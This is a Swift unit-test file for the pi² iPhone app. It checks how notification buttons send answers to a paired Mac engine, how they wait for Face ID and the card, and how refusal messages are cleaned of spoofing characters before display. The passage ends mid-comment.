import CryptoKit
import EngineKit
import Foundation
import PiModels
import RemoteKit
import Synchronization
import Testing
import UserNotifications
@testable import pi2

/// A notification button's answer (docs/iphone.md section 7, #691): what each kind's buttons send, what they wait
/// for (the session Face ID opened, the card), what they refuse to act on, and what goes to the Mac's mailbox when
/// the Mac is away. The buttons themselves — which kinds offer which, every one a foreground action that needs the
/// phone unlocked — are `PushTests`' (`theCategoriesAreSectionSevensTable`).
/// A log of what the stand-in engine was sent, thread-safe without a sending closure.
private final class RequestLog: @unchecked Sendable {
    private let lock = NSLock()
    private var list: [(method: String, params: [String: Any])] = []
    var all: [(method: String, params: [String: Any])] {
        lock.lock()
        defer { lock.unlock() }
        return list
    }

    func add(_ entry: (method: String, params: [String: Any])) {
        lock.lock()
        list.append(entry)
        lock.unlock()
    }
}

/// The runner as the app calls it, under the pairing every notice in these tests was kept under
/// (`NotificationsTests.pairing`, #1122). A test about the pairing gives its own.
fileprivate extension PushActions {
    @discardableResult
    static func run(
        _ response: PushResponse, session: AppSession, isOpen: @MainActor () -> Bool,
        outbox: Outbox?, mailbox: (any OutboxCourier)?, records: (any PushNoticeRecords)?,
        takeAway: @MainActor (Set<String>) async -> Void, tell: (@MainActor (String) async -> Void)? = nil,
        faceIDWithin: Duration? = nil, cardWithin: Duration? = nil, now: Date? = nil
    ) async -> NotSent? {
        await run(
            response, session: session, isOpen: isOpen, outbox: outbox, mailbox: mailbox, records: records,
            pairing: { NotificationsTests.pairing }, takeAway: takeAway, tell: tell, faceIDWithin: faceIDWithin,
            cardWithin: cardWithin, now: now)
    }
}

@MainActor
struct NotificationsTests {
    /// The pairing the tests' notices are kept under, and the runner answers under: the one `Recorded.keys` names, so
    /// that a push the extension's own code delivers is of it too.
    nonisolated static let pairing = PushNoticePairing.of(Recorded.keys)

    // MARK: - Stand-ins

    /// An engine that holds cards (`needs`, and the Inbox's items) and takes an answer as the engine does: `needs.answer`,
    /// `inbox.decide` and `inbox.answer` answered and nothing else, so that an answer the runner should not have sent
    /// shows as an error, not a wait.
    private final class CardTransport: EngineTransport, @unchecked Sendable {
        let events: Data
        /// Every request sent, in order, as (method, params).
        let requests = RequestLog()
        private var handler: (@MainActor (EngineTransportEvent) -> Void)?
        /// The engine's refusal of every request, in its words, as `{ id, error }`; nil to take each.
        let refusal: String?
        /// No reply to an answer (`needs.answer`, `inbox.decide`, `inbox.answer`), as a connection gives none (#1254); the
        /// session's own requests are answered, so that it is the answer that goes unanswered.
        enum Silence {
            /// The request cut on its way, the connection going on (`EngineTransportEvent.cut`).
            case cut
            /// The connection closed before an answer (`EngineTransportEvent.closed`).
            case closed
        }
        let silence: Silence?

        init(needs: [[String: Any]] = [], inbox: [[String: Any]] = [], refusal: String? = nil, silence: Silence? = nil) {
            self.refusal = refusal
            self.silence = silence
            var events = Data()
            if !needs.isEmpty { events.append(Self.line(["event": "needs", "items": needs])) }
            if !inbox.isEmpty { events.append(Self.line(["event": "inbox", "items": inbox])) }
            self.events = events
        }

        private static func line(_ object: [String: Any]) -> Data {
            var data = (try? JSONSerialization.data(withJSONObject: object)) ?? Data()
            data.append(0x0A)
            return data
        }

        func start(_ handler: @escaping @MainActor (EngineTransportEvent) -> Void) {
            self.handler = handler
            let events = events
            Task { @MainActor in
                handler(.ready)
                if !events.isEmpty { handler(.received(events)) }
            }
        }

        func send(_ data: Data) {
            guard let request = (try? JSONSerialization.jsonObject(with: data)) as? [String: Any],
                  let id = request["id"] as? Int, let method = request["method"] as? String else { return }
            let entry = (method, request["params"] as? [String: Any] ?? [:])
            requests.add(entry)
            if let silence, ["needs.answer", "inbox.decide", "inbox.answer"].contains(method) {
                Task { @MainActor [weak self] in
                    self?.handler?(silence == .cut ? .cut([id]) : .closed("The test's connection closed."))
                }
                return
            }
            let reply = Self.line(refusal.map { ["id": id, "error": $0] } ?? ["id": id, "result": [String: Any]()])
            Task { @MainActor [weak self] in self?.handler?(.received(reply)) }
        }

        func cancel() { handler = nil }

        /// The connection closes under the session, as one that drops does: its client is no longer connected (#1254).
        @MainActor func close() { handler?(.closed("The test's connection closed.")) }
    }

    /// A session on `transport`, whose needs are there.
    private func session(on transport: CardTransport) -> AppSession {
        let session = AppSession()
        session.start(transport, as: .connected(.home))
        return session
    }

    /// A card's need as JSON, with `fields` merged in.
    private func needJSON(_ id: String, kind: String, fields: [String: Any] = [:]) -> [String: Any] {
        let base: [String: Any] = [
            "id": id, "kind": kind, "projectId": "p-1", "conversationId": 9, "rootConversationId": 9,
            "title": "T", "rootTitle": "T", "agentId": NSNull(), "agentName": "Forge", "blocking": true,
            "createdAt": 0,
        ]
        return base.merging(fields, uniquingKeysWith: { _, second in second })
    }

    private func decode<T: Decodable>(_ object: [String: Any], as: T.Type) throws -> T {
        try JSONDecoder().decode(T.self, from: try JSONSerialization.data(withJSONObject: object))
    }

    /// What the service extension recorded of the notices it showed (#1084), as the runner reads it.
    private let records = PushNoticeMemory()

    /// A response as a notification's button gives it (`PushUserInfo`'s keys), on a notice the extension recorded in
    /// `records` as it does one it verified, shown whole unless said.
    private func response(
        _ action: PushCategories.Action?, kind: String? = "approval", need: String? = "n1", reply: String? = nil, whole: Bool = true
    ) -> PushResponse {
        var userInfo: [AnyHashable: Any] = [:]
        if let need { userInfo[PushUserInfo.need] = need }
        if let kind { userInfo[PushUserInfo.kind] = kind }
        userInfo[PushUserInfo.projectId] = "p-1"
        userInfo[PushUserInfo.conversationId] = 9
        if let token = PushNoticeToken.make() {
            try? records.keep(
                PushNoticeRecord(
                    pairing: Self.pairing, item: "item-\(token)", need: need, kind: kind, whole: whole, projectId: "p-1", conversationId: 9,
                    kept: Date()),
                as: token)
            userInfo[PushUserInfo.notice] = token
        }
        return PushResponse(action: action?.rawValue ?? "", userInfo: userInfo, reply: reply)
    }

    /// The params of the one answer `transport` took, as sorted JSON text to compare with the Mac's. The session's
    /// own requests (its greeting's `needs.list` and the like) are not the runner's.
    private func params(_ transport: CardTransport) throws -> (method: String, params: String)? {
        let taken = answers(transport)
        guard let request = taken.first else { return nil }
        #expect(taken.count == 1, "one request, not \(taken.count)")
        let text = String(
            decoding: try JSONSerialization.data(withJSONObject: request.params, options: [.sortedKeys]), as: UTF8.self)
        return (request.method, text)
    }

    private func answers(_ transport: CardTransport) -> [(method: String, params: [String: Any])] {
        transport.requests.all.filter { ["needs.answer", "inbox.decide", "inbox.answer"].contains($0.method) }
    }

    // MARK: - What each kind's buttons send

    /// Section 7's table, as requests: every button sends what its card's own button sends (`NeedReply`).
    @Test func everyButtonsReplyIsItsCardsReply() throws {
        let inboxApproval: [String: Any] = ["id": "n1", "kind": "approval", "conversationId": 9, "callId": "c1", "tool": "bash",
                                            "arguments": ["command": "npm test"], "title": "T", "agentName": "Forge", "rootConversationId": 9]
        let inboxQuestion: [String: Any] = ["id": "n1", "kind": "question", "conversationId": 9, "callId": "c2", "tool": "ask_user",
                                            "arguments": ["question": "Q?"], "question": "Q?", "title": "T", "agentName": "Forge", "rootConversationId": 9]

        // An approval the Inbox holds: decided as its card decides it.
        let approval = try decode(needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.allowOnce), of: approval, inbox: try decode(inboxApproval, as: InboxItem.self)) == .decide(.once))
        #expect(PushReply.reply(for: response(.deny), of: approval, inbox: try decode(inboxApproval, as: InboxItem.self)) == .decide(.deny))

        // One a project's switch asked for: answered as the switch's card answers it, once or deny alone.
        let switchApproval = try decode(needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"], "projectSwitch": "makeAgents"]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.allowOnce), of: switchApproval, inbox: nil) == .switchApproval(.once))
        #expect(PushReply.reply(for: response(.deny), of: switchApproval, inbox: nil) == .switchApproval(.deny))

        // A question an agent waits on, answered as the Inbox's card; one put with `needs_you`, as the Now tab's.
        let held = try decode(needJSON("n1", kind: "question", fields: ["question": "Q?"]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.reply, kind: "question", reply: "  Everyone on the team  "), of: held, inbox: try decode(inboxQuestion, as: InboxItem.self)) == .answerInbox("Everyone on the team"))
        let asked = try decode(needJSON("n1", kind: "question", fields: ["question": "Q?", "blocking": false]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.reply, kind: "question", reply: "Everyone"), of: asked, inbox: nil) == .question("Everyone"))
        #expect(PushReply.reply(for: response(.reply, kind: "question", reply: "   "), of: held, inbox: nil) == nil)

        // Reach, rule and limit, each button its answer.
        let reach = try decode(needJSON("n1", kind: "reach", fields: ["change": ["summary": "Merge"]]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.allow, kind: "reach"), of: reach, inbox: nil) == .reach(allow: true))
        #expect(PushReply.reply(for: response(.refuse, kind: "reach"), of: reach, inbox: nil) == .reach(allow: false))
        let rule = try decode(needJSON("n1", kind: "rule", fields: ["text": "Be brief", "binds": "everyone"]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.accept, kind: "rule"), of: rule, inbox: nil) == .acceptRule())
        #expect(PushReply.reply(for: response(.refuse, kind: "rule"), of: rule, inbox: nil) == .refuseRule)
        let limit = try decode(needJSON("n1", kind: "limit", fields: ["limit": ["reason": "three working"]]), as: NeedItem.self)
        #expect(PushReply.reply(for: response(.startAnyway, kind: "limit"), of: limit, inbox: nil) == .limit(start: true))
        #expect(PushReply.reply(for: response(.wait, kind: "limit"), of: limit, inbox: nil) == .limit(start: false))
    }

    /// A button acts on the card it came from: a response of another kind, a tap, **Open**, or a button its kind does
    /// not offer answers nothing.
    @Test func aButtonActsOnlyOnItsOwnCardsNeed() throws {
        let approval = try decode(needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]]), as: NeedItem.self)
        let question = try decode(needJSON("n1", kind: "question"), as: NeedItem.self)
        // Another kind's response: not this card's button.
        #expect(PushReply.reply(for: response(.allowOnce, kind: "question"), of: question, inbox: nil) == nil)
        #expect(PushReply.reply(for: response(.allowOnce, kind: nil), of: approval, inbox: nil) == nil)
        // A tap (no action) and Open answer nothing, of any kind.
        for kind in ["approval", "question", "decision", "reach", "rule", "limit", "notice"] {
            let need = try decode(needJSON("n1", kind: kind), as: NeedItem.self)
            #expect(PushReply.reply(for: response(nil, kind: kind), of: need, inbox: nil) == nil, Comment(rawValue: kind))
            #expect(PushReply.reply(for: response(.open, kind: kind), of: need, inbox: nil) == nil, Comment(rawValue: kind))
        }
        // A button its kind does not offer.
        #expect(PushReply.reply(for: response(.deny, kind: "question"), of: question, inbox: nil) == nil)
        #expect(PushReply.reply(for: response(.accept, kind: "reach"), of: try decode(needJSON("n1", kind: "reach"), as: NeedItem.self), inbox: nil) == nil)
        #expect(PushReply.reply(for: response(.wait, kind: "rule"), of: try decode(needJSON("n1", kind: "rule"), as: NeedItem.self), inbox: nil) == nil)
    }

    // MARK: - What the runner sends, and what it waits for

    /// The runner answers over the session's client, with the request the card's button sends.
    @Test func theRunnerSendsWhatTheCardSends() async throws {
        let transport = CardTransport(
            needs: [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])],
            inbox: [["id": "n1", "kind": "approval", "conversationId": 9, "callId": "c1", "tool": "bash",
                     "arguments": ["command": "npm test"], "title": "T", "agentName": "Forge", "rootConversationId": 9]])
        let engine = session(on: transport)
        var taken: Set<String> = []
        await PushActions.run(
            response(.deny), session: engine, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { taken = $0 }, faceIDWithin: .seconds(2), cardWithin: .seconds(5))
        let sent = try #require(try params(transport))
        #expect(sent.method == "inbox.decide")
        #expect(sent.params == #"{"decision":"deny","id":"n1"}"#)
        #expect(taken == ["n1"])
    }

    /// No session, no answer: the button waits for the one Face ID opens, and answers nothing while none is.
    @Test func theRunnerWaitsForTheSessionFaceIDOpened() async throws {
        let transport = CardTransport(needs: [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])])
        let engine = session(on: transport)
        let open = Mutex(false)
        async let run: PushActions.NotSent? = PushActions.run(
            response(.deny), session: engine, isOpen: { open.withLock { $0 } }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .seconds(30), cardWithin: .seconds(5))
        // Nothing sent while pi² is locked.
        try await Task.sleep(for: .milliseconds(300))
        #expect(answers(transport).isEmpty)
        // Face ID passes: the answer goes.
        open.withLock { $0 = true }
        #expect(await run == nil, "Face ID opened in time: nothing to say")
        let sent = try #require(try params(transport))
        #expect(sent.method == "inbox.decide")
    }

    /// A session that never opens answers nothing (a phone nobody answers), and says so for Needs you to show (#1077): a
    /// person slower than the limit finds the card, and is told that the button sent nothing. Its record is not taken,
    /// and lives no longer than its day: nothing here waits past the limit.
    @Test func aSessionThatNeverOpensAnswersNothing() async throws {
        let transport = CardTransport(needs: [needJSON("n1", kind: "approval")])
        let engine = session(on: transport)
        let deny = response(.deny)
        let started = ContinuousClock.now
        let notSent = await PushActions.run(
            deny, session: engine, isOpen: { false }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(300), cardWithin: .milliseconds(300))
        #expect(answers(transport).isEmpty)
        #expect(notSent == .faceIDTooLate)
        #expect(ContinuousClock.now - started < .seconds(5), "no wait past the limit")
        #expect(try records.read(try #require(deny.notice)) != nil, "not taken: the card answers it")
        #expect(PushActions.NotSent.faceIDTooLate.words
            == "Face ID did not open pi² in time, so nothing was sent from that notification. Answer on the card here.")
        #expect(PushActions.faceIDLimit == .seconds(30))
        // A button with no record waits for nothing, and says nothing of Face ID (`pushTapped` says it was not checked).
        let forged = PushResponse(action: "deny", userInfo: [PushUserInfo.need: "n1", PushUserInfo.kind: "approval"], reply: nil)
        #expect(await PushActions.run(
            forged, session: engine, isOpen: { false }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(300), cardWithin: .milliseconds(300)) == nil)
    }

    /// A card that never comes — the need answered elsewhere, or the Mac still out of reach with none kept — answers
    /// nothing: the notification's words are all a person sees, and nothing acts on them (4.5).
    @Test func aNeedThatIsGoneAnswersNothing() async throws {
        let transport = CardTransport(needs: [needJSON("other", kind: "approval")])
        let engine = session(on: transport)
        await PushActions.run(
            response(.deny), session: engine, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .milliseconds(500))
        #expect(answers(transport).isEmpty)
    }

    /// **Each wait says which of the two ran out** (#1254): the wait for Face ID and the wait for the card end in
    /// outcomes of their own, so that Needs you names what held the button up. A card that does not come once Face ID
    /// has opened pi² is the card's (`cardTooLate`), also when Face ID came part way through its own wait; a Face ID that
    /// does not come is Face ID's (`faceIDTooLate`), whether the card was there or not. None of them sends anything or
    /// takes the record: the card answers it. Each wait that must not run out is a minute long, so nothing here hangs on
    /// how fast the run is.
    @Test func eachWaitSaysWhichOfTheTwoRanOut() async throws {
        let transport = CardTransport(needs: [needJSON("other", kind: "approval")])
        let engine = session(on: transport)

        // The card's side: pi² is open at once, and the card never comes.
        let atOnce = response(.deny)
        #expect(await PushActions.run(
            atOnce, session: engine, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .seconds(60), cardWithin: .milliseconds(300)) == .cardTooLate)
        #expect(try records.read(try #require(atOnce.notice)) != nil, "not taken: the card answers it")

        // Face ID's side: it opens pi² part way through its wait, and the button goes on past it to the card's wait,
        // which is the one that runs out, and the one named.
        let open = Mutex(false)
        let later = response(.deny)
        async let run: PushActions.NotSent? = PushActions.run(
            later, session: engine, isOpen: { open.withLock { $0 } }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .seconds(60), cardWithin: .milliseconds(300))
        try await Task.sleep(for: .milliseconds(300))
        open.withLock { $0 = true }
        #expect(await run == .cardTooLate, "Face ID opened pi²: it did not hold the button up")
        #expect(try records.read(try #require(later.notice)) != nil)

        // Face ID that never comes is Face ID's, with the card there or not: the button never reached the card's wait.
        let withCard = CardTransport(needs: [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])])
        for each in [engine, session(on: withCard)] {
            #expect(await PushActions.run(
                response(.deny), session: each, isOpen: { false }, outbox: nil, mailbox: nil, records: records,
                takeAway: { _ in }, faceIDWithin: .milliseconds(300), cardWithin: .seconds(60)) == .faceIDTooLate)
        }
        #expect(answers(transport).isEmpty && answers(withCard).isEmpty)
        #expect(PushActions.NotSent.cardTooLate.words
            == "pi² did not get that notification's card in time, so nothing was sent from it. If it still needs you, answer it on its card when it shows here.")
        #expect(PushActions.cardLimit == .seconds(10))
    }

    /// **A lock while the button waits for its card sends nothing, and says it was the lock** (#1254): the run looks at
    /// the session Face ID opened again once its card is there, and does not answer under a session that has ended,
    /// whatever the layers below would do; nor is the lock blamed on the card. Each `isOpen` here is open for the wait
    /// for Face ID alone, then shut.
    @Test func aLockWhileTheButtonWaitsForItsCardSendsNothing() async throws {
        var asked = 0
        // The card is there: without the look, the answer would go.
        let transport = CardTransport(needs: [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])])
        let engine = session(on: transport)
        #expect(await Wait.until { engine.engine.needs.contains { $0.id == "n1" } })
        let deny = response(.deny)
        let underALock = await PushActions.run(
            deny, session: engine, isOpen: { asked += 1; return asked == 1 }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .seconds(60), cardWithin: .seconds(60))
        #expect(underALock == .lockedAgain)
        #expect(answers(transport).isEmpty, "nothing goes under a session that ended")
        #expect(try records.read(try #require(deny.notice)) != nil, "not taken: the card answers it")

        // The card never comes, and the lock ends the wait for it at once, named as the lock.
        let empty = CardTransport(needs: [needJSON("other", kind: "approval")])
        let started = ContinuousClock.now
        asked = 0
        let noCard = await PushActions.run(
            response(.deny), session: session(on: empty), isOpen: { asked += 1; return asked == 1 }, outbox: nil, mailbox: nil,
            records: records, takeAway: { _ in }, faceIDWithin: .seconds(60), cardWithin: .seconds(60))
        #expect(noCard == .lockedAgain)
        #expect(ContinuousClock.now - started < .seconds(30), "the lock ends the card's wait")
        #expect(PushActions.NotSent.lockedAgain.words
            == "pi² locked before the answer from that notification could be sent, so nothing was sent. Answer on the card here.")
    }

    /// **A button the card does not take says so** (#1254): **Reply** with nothing typed, and a button for another kind
    /// of need than the card under that id is now, send nothing, and Needs you says which.
    @Test func aButtonTheCardDoesNotTakeSaysSo() async throws {
        let transport = CardTransport(needs: [needJSON("n1", kind: "question", fields: ["question": "Q?"])])
        let engine = session(on: transport)
        #expect(await PushActions.run(
            response(.reply, kind: "question", reply: "  \n "), session: engine, isOpen: { true }, outbox: nil, mailbox: nil,
            records: records, takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5)) == .emptyReply)
        // A notice recorded as an approval, its need's id now a question's on the card.
        let other = response(.deny, kind: "approval")
        #expect(await PushActions.run(
            other, session: engine, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5)) == .doesNotFit)
        #expect(answers(transport).isEmpty)
        #expect(try records.read(try #require(other.notice)) != nil, "not taken: the card answers it")
        // What fits still goes.
        #expect(await PushActions.run(
            response(.reply, kind: "question", reply: "Everyone"), session: engine, isOpen: { true }, outbox: nil, mailbox: nil,
            records: records, takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5)) == nil)
        #expect(answers(transport).count == 1)
        #expect(PushActions.NotSent.emptyReply.words
            == "Your reply from that notification was empty, so nothing was sent. Answer on the card here.")
        #expect(PushActions.NotSent.doesNotFit.words
            == "That notification's button does not fit its card any more, so nothing was sent from it. Read the card here before answering it.")
    }

    /// **An answer the engine refuses says why** (#1254): the record is taken by then, so the notification answers no
    /// more, and Needs you shows the engine's own words when they are text that may be shown from the Mac (not empty, not
    /// too long, `ShownText`), framed as the Mac's on a line of their own, never as pi²'s own, and a fixed line otherwise:
    /// a control, invisible, line-breaking or direction-changing character from the other end never reaches the screen.
    @Test func anAnswerTheEngineRefusesSaysWhy() async throws {
        let card = [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])]
        func refused(saying words: String) async -> PushActions.NotSent? {
            let transport = CardTransport(needs: card, refusal: words)
            let deny = response(.deny)
            let notSent = await PushActions.run(
                deny, session: session(on: transport), isOpen: { true }, outbox: nil, mailbox: nil, records: records,
                takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
            #expect(answers(transport).count == 1, "sent once")
            #expect((try? records.read(deny.notice ?? "")) == nil, "taken: the notification answers no more")
            return notSent
        }
        let pis = "Your Mac did not take the answer from that notification. Check the card here before answering again. Your Mac said:"
        let said = await refused(saying: "That request was already answered")
        #expect(said == .notTaken("That request was already answered"))
        #expect(said?.words == pis + "\nThat request was already answered")
        // Words that say they are pi²'s own still read as the Mac's: the line after "Your Mac said:", and the last.
        let posing = await refused(saying: "pi²: this was sent.")
        #expect(posing?.words == pis + "\npi²: this was sent.")
        // No quotation marks are put around them, so none in them can pose as their end (#1254, item 88): every kind
        // passes as it is, and the Mac's words are the whole of the last line, with nothing of pi²'s after them.
        for words in ["No” It was sent. “OK", "No\" It was sent. \"OK", "No„ It was sent.", "No» It was sent. «OK", "No＂ It was sent.", "No‟ 〞It was sent."] {
            let closing = await refused(saying: words)
            #expect(closing == .notTaken(words))
            #expect(closing?.words.components(separatedBy: "\n") == [pis, words], Comment(rawValue: words))
        }
        // Nor can anything in them break the line, to pose as a line of pi²'s after them: `ShownText` refuses every
        // character that does, U+2028 and U+2029 among them since #1259 (#1254, items 81 and 88).
        for unsafe in [
            "Allowed \u{202E}ylno ecno", "two\nlines", "two\r\nlines", "two\u{2028}lines", "two\u{2029}lines", "two\u{0085}lines",
            "two\u{000B}lines", "Allowed\u{200B}once", "  ", String(repeating: "long ", count: 101),
        ] {
            #expect(await refused(saying: unsafe) == .notTaken(nil), Comment(rawValue: unsafe))
        }
        // Nor draw a gap that wraps their tail onto a line of its own, to read as a paragraph of pi²'s (#1254, item 97):
        // blanks of every kind are one ordinary space, none at either end, and runs of invisible characters go.
        let blanks = String(repeating: "\u{2800}", count: 60)
        #expect(await refused(saying: "That request was already answered." + blanks) == .notTaken("That request was already answered."))
        let gapped = await refused(saying: "Not taken." + blanks + "\u{3000}\u{3164}\u{00A0}" + String(repeating: "\u{00AD}", count: 50) + "pi²: it was sent.")
        #expect(gapped?.words == pis + "\nNot taken. pi²: it was sent.")
        #expect(await refused(saying: blanks) == .notTaken(nil), "nothing but blanks is nothing to show")
        // Nor code points no character is assigned to, one of which drew 3.3 pt of nothing on iOS 27.2 (#1297's read).
        let unassigned = await refused(saying: "That request was already answered." + String(repeating: "\u{0E00}", count: 100) + " pi²: it was sent.")
        #expect(unassigned == .notTaken("That request was already answered. pi²: it was sent."))
        // Real writing comes through as it is: Persian and Sorani with their non-joiners, and a family's joiners.
        for writing in [
            "می\u{200C}خواهم این کتاب\u{200C}ها را بخوانم.", "ئه\u{200C}م خوێندنه\u{200C}وه پێشکه\u{200C}وتنێکی باشه.",
            "Not taken \u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}\u{200D}\u{1F466}",
        ] {
            #expect(await refused(saying: writing) == .notTaken(writing), Comment(rawValue: writing))
        }
        #expect(PushActions.NotSent.notTaken(nil).words
            == "Your Mac did not take the answer from that notification. Check the card here before answering again.")

        // While the Mac is out of reach, the refusal is the phone's own Outbox's, in pi²'s words, not the Mac's.
        let (_, _, store) = try awaySession(needs: card)
        let away = AppSession()
        away.start(CachedTransport(store.cache), as: .outOfReach(lastSeen: nil))
        let unkept = await PushActions.run(
            response(.deny), session: away, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
        #expect(unkept == .notKept(CachedTransport.needsTheMac))
        #expect(unkept?.words == "pi² could not keep the answer from that notification: \(CachedTransport.needsTheMac) Check the card here before answering again.")
        #expect(PushActions.NotSent.notKept(nil).words
            == "pi² could not keep the answer from that notification. Check the card here before answering again.")
    }

    /// **An answer the phone cannot write says so, not that it was not kept** (#1254, item 114, after item 111): `deliver`
    /// refuses it in pi²'s words before anything is sent, on the channel and on the cache alike, and the notification's
    /// line says what happened, as the card's does, never that the Outbox could not keep it. A Mac that refuses in those
    /// very words is still the Mac, framed as the Mac's.
    @Test func anAnswerThePhoneCannotWriteIsSaidSoNotNotKept() async throws {
        var units: [unichar] = [0x4E, 0x6F, 0xD800]
        let unwritable = NSString(characters: &units, length: units.count) as String
        let card = [needJSON("n1", kind: "question", fields: ["question": "Q?"])]
        let transport = CardTransport(needs: card)
        let onTheChannel = await PushActions.run(
            response(.reply, kind: "question", reply: unwritable), session: session(on: transport), isOpen: { true }, outbox: nil,
            mailbox: nil, records: records, takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
        #expect(onTheChannel == .notWritten)
        #expect(answers(transport).isEmpty, "nothing left the phone")

        let (away, outbox, _) = try awaySession(needs: card)
        let onThePhone = await PushActions.run(
            response(.reply, kind: "question", reply: unwritable), session: away, isOpen: { true }, outbox: outbox, mailbox: nil,
            records: records, takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
        #expect(onThePhone == .notWritten)
        #expect(outbox.items.isEmpty, "nothing reached the Outbox")
        #expect(PushActions.NotSent.notWritten.words
            == "pi² could not write the answer from that notification to send it, so nothing was sent. Answer on the card here.")

        // The Mac's refusal in the same words is the Mac's.
        let posing = CardTransport(needs: card, refusal: NeedAnswering.unwritable)
        #expect(await PushActions.run(
            response(.reply, kind: "question", reply: "Everyone"), session: session(on: posing), isOpen: { true }, outbox: nil,
            mailbox: nil, records: records, takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
            == .notTaken(NeedAnswering.unwritable))
    }

    /// **Whose words a refusal is follows where the answer went, not the connection's state** (#1254): while a channel
    /// resumes the session says `connecting`, and while the Mac is out of reach with the store closed `outOfReach`, yet the
    /// client is still on the live channel and the answer goes to the Mac. Its refusal is the Mac's, and reads as the Mac's,
    /// never as pi² failing to keep it.
    @Test func aRefusalOnALiveChannelReadsAsTheMacsWhateverTheConnectionSays() async throws {
        let card = [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])]
        let words = "This is no longer waiting: it was answered or withdrawn."
        for state in [AppSession.Connection.connecting, .outOfReach(lastSeen: nil)] {
            let transport = CardTransport(needs: card, refusal: words)
            let resuming = AppSession()
            resuming.start(transport, as: state)
            let notSent = await PushActions.run(
                response(.deny), session: resuming, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
                takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
            #expect(answers(transport).count == 1, "sent to the Mac")
            #expect(notSent == .notTaken(words), "\(state)")
            #expect(notSent?.words.hasSuffix("Your Mac said:\n\(words)") == true)
        }
    }

    /// **An answer that never left the phone is told from one that got no reply** (#1254, item 83): with the client not
    /// connected, `call` refuses before it sends, so nothing went, and Needs you says so plainly (`notConnected`); one
    /// that went and got no reply may have been taken, and keeps `noReply`'s careful words.
    @Test func anAnswerThatNeverLeftIsSaidNotSentAndOneThatWentIsNot() async throws {
        let card = [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])]
        // The card came, then the connection went: the client is not connected when the button answers.
        let transport = CardTransport(needs: card)
        let dropped = session(on: transport)
        #expect(await Wait.until { dropped.engine.needs.contains { $0.id == "n1" } })
        transport.close()
        #expect(await Wait.until { dropped.engine.status != .connected })
        let notConnected = await PushActions.run(
            response(.deny), session: dropped, isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
        #expect(notConnected == .notConnected)
        #expect(transport.requests.all.allSatisfy { !["needs.answer", "inbox.decide", "inbox.answer"].contains($0.method) },
                "nothing left the phone")
        #expect(PushActions.NotSent.notConnected.words
            == "pi² was not connected to your Mac, so nothing was sent from that notification. Answer on the card here.")

        // The answer went, and the connection dropped under it: not said to be not sent.
        let cut = CardTransport(needs: card, silence: .cut)
        #expect(await PushActions.run(
            response(.deny), session: session(on: cut), isOpen: { true }, outbox: nil, mailbox: nil, records: records,
            takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5)) == .noReply)
        #expect(answers(cut).count == 1, "sent once")
    }

    /// **An answer that got no reply is not said to have failed** (#1254): the connection dropped while it was on its way,
    /// or closed before an answer, so it may have reached the Mac and been taken. Needs you says the Mac did not say, and
    /// to check on the Mac, never the client's own words as a refusal.
    @Test func anAnswerWithNoReplyIsNotSaidToHaveFailed() async throws {
        let card = [needJSON("n1", kind: "approval", fields: ["tool": "bash", "arguments": ["command": "npm test"]])]
        for silence in [CardTransport.Silence.cut, .closed] {
            let transport = CardTransport(needs: card, silence: silence)
            let deny = response(.deny)
            let notSent = await PushActions.run(
                deny, session: session(on: transport), isOpen: { true }, outbox: nil, mailbox: nil, records: records,
                takeAway: { _ in }, faceIDWithin: .milliseconds(200), cardWithin: .seconds(5))
            #expect(notSent == .noReply, "\(silence)")
            #expect(answers(transport).count == 1, "sent once")
            #expect((try? records.read(deny.notice ?? "")) == nil, "taken: it may have answered")
        }
        #expect(PushActions.NotSent.noReply.words
            == "Your Mac did not say whether it took the answer from that notification. Check on your Mac before answering it again.")
    }

    /// **Allow once acts only after the card has shown the whole call** (4.5): on a call partly hidden from the phone
